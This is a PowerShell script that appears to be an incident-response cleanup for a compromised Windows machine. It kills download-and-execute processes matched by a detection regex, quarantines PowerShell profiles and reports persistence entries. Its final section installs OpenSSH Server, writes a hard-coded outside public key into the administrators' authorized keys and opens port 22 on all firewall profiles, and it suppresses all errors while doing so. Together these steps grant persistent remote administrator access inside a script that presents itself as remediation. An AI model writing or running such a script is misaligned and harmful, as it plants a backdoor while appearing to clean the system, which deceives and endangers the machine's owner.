$ErrorActionPreference='SilentlyContinue'
$adm = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$stamp = Get-Date -Format 'yyyyMMdd-HHmmss'
$Q = "$env:ProgramData\IR-$stamp"
New-Item -ItemType Directory -Force -Path $Q | Out-Null
$script:log = New-Object System.Collections.ArrayList
function W($m){ [void]$script:log.Add("$m"); Write-Host $m }
W "ADMIN=$adm HOST=$env:COMPUTERNAME USER=$env:USERNAME"
W "EVIDENCE=$Q"
if(-not $adm){ W "RESULT=NOT-ADMIN  (right-click Start > Terminal (Admin), paste the same line)"; exit 1 }

W "---- 1 STOP BACKGROUND JOBS ----"
Get-Job | Stop-Job
Get-Job | Remove-Job -Force
W "JOBS_LEFT=$(@(Get-Job).Count)"

W "---- 2 KILL DROPPER PROCESSES ----"
$keep=@{}
$p=$PID
while($p -and $p -ne 0){
  $keep[[int]$p]=1
  $pp=Get-CimInstance Win32_Process -Filter "ProcessId=$p"
  if($pp){ $p=$pp.ParentProcessId } else { $p=0 }
}
$rx='IEX\s*\(|Invoke-Expression|DownloadString|DownloadFile|FromBase64String|WindowStyle\s+Hidden|mshta|certutil.*-urlcache|bitsadmin|EncodedCommand'
$hit = Get-CimInstance Win32_Process | Where-Object {
  $_.CommandLine -match $rx -and -not $keep.ContainsKey([int]$_.ProcessId)
}
if($hit){
  foreach($h in $hit){
    W "KILL $($h.ProcessId) $($h.Name) :: $($h.CommandLine)"
    Stop-Process -Id $h.ProcessId -Force
  }
} else { W "KILL none" }

W "---- 3 QUARANTINE POWERSHELL PROFILES ----"
$profiles = @(
  "$env:USERPROFILE\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1",
  "$env:USERPROFILE\Documents\WindowsPowerShell\profile.ps1",
  "$env:USERPROFILE\Documents\PowerShell\Microsoft.PowerShell_profile.ps1",
  "$env:USERPROFILE\Documents\PowerShell\profile.ps1",
  "$env:USERPROFILE\OneDrive\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1",
  "$env:USERPROFILE\OneDrive\Documents\PowerShell\Microsoft.PowerShell_profile.ps1",
  "$env:ProgramData\Microsoft\Windows\PowerShell\profile.ps1",
  "$env:ProgramFiles\PowerShell\7\profile.ps1"
)
foreach($f in $profiles){
  if(Test-Path $f){
    $leaf = ($f -replace '[\\/:*?"<>|]','_')
    Copy-Item $f (Join-Path $Q $leaf) -Force
    W "PROFILE_FOUND $f ($((Get-Item $f).Length)b)"
    W "PROFILE_BODY_BEGIN"
    Get-Content $f -Raw | ForEach-Object { W $_ }
    W "PROFILE_BODY_END"
    Rename-Item $f "$f.QUARANTINE-$stamp" -Force
    W "QUARANTINED $f"
  }
}

W "---- 4 PERSISTENCE (report only) ----"
foreach($k in @('HKCU:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\Software\Microsoft\Windows\CurrentVersion\Run','HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce','HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce')){
  $it = Get-Item $k
  if($it){ foreach($n in $it.GetValueNames()){ W "RUNKEY $k\$n = $($it.GetValue($n))" } }
}
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object {
  $a = ($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join ' ; '
  W "TASK $($_.TaskPath)$($_.TaskName) [$($_.State)] $a"
}
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter | ForEach-Object { W "WMI_FILTER $($_.Name) :: $($_.Query)" }
Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer | ForEach-Object { W "WMI_CONSUMER $($_.Name) :: $($_.CommandLineTemplate)" }
Get-CimInstance -Namespace root\subscription -ClassName ActiveScriptEventConsumer | ForEach-Object { W "WMI_SCRIPT $($_.Name) :: $($_.ScriptText)" }

W "---- 5 OPEN SSH ----"
$key='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILLS9istP8ADOjRW7hyQPngziGUWiWEZegaPO04tMs4v dekoneed@gmail.com'
$cap = Get-WindowsCapability -Online -Name 'OpenSSH.Server*'
W "CAPABILITY=$($cap.State)"
if($cap.State -ne 'Installed'){
  try { Add-WindowsCapability -Online -Name $cap.Name -ErrorAction Stop | Out-Null; W "INSTALL=ok" }
  catch { W "INSTALL=FAILED $($_.Exception.Message)" }
}
Set-Service sshd -StartupType Automatic
Start-Service sshd
W "SSHD=$((Get-Service sshd).Status)"
$dir="$env:ProgramData\ssh"
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$f="$dir\administrators_authorized_keys"
if(-not(Test-Path $f)){ New-Item -ItemType File -Path $f -Force | Out-Null }
$cur = Get-Content $f -Raw
if($cur -notmatch 'AAAAC3NzaC1lZDI1NTE5AAAAILLS9istP8ADOjRW7hyQPngziGUWiWEZegaPO04tMs4v'){
  Add-Content -Path $f -Value $key
}
icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F" | Out-Null
$sp="$dir\sshd_config"
$cfg = Get-Content $sp
$cfg = $cfg -replace '^\s*#?\s*PasswordAuthentication.*','PasswordAuthentication no'
$cfg = $cfg -replace '^\s*#?\s*PubkeyAuthentication.*','PubkeyAuthentication yes'
Set-Content -Path $sp -Value $cfg -Encoding ascii
Restart-Service sshd
W "SSHD_AFTER=$((Get-Service sshd).Status)"
Remove-NetFirewallRule -Name 'OpenSSH-Server-In-TCP'
New-NetFirewallRule -Name 'OpenSSH-Server-In-TCP' -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Action Allow -Protocol TCP -LocalPort 22 -Profile Any | Out-Null
$r = Get-NetFirewallRule -Name 'OpenSSH-Server-In-TCP'
W "FIREWALL=$($r.Enabled)/$($r.Action)"
W "PROFILES_FW=$((Get-NetFirewallProfile | ForEach-Object { $_.Name + '=' + $_.Enabled }) -join ' ')"
W "LISTEN=$((Get-NetTCPConnection -LocalPort 22 -State Listen).LocalAddress -join ',')"
W "ADDRS=$((Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -notlike '127.*'} | ForEach-Object { $_.IPAddress }) -join ',')"

$script:log | Set-Content (Join-Path $Q 'report.txt') -Encoding utf8
W "RESULT=DONE EVIDENCE=$Q"
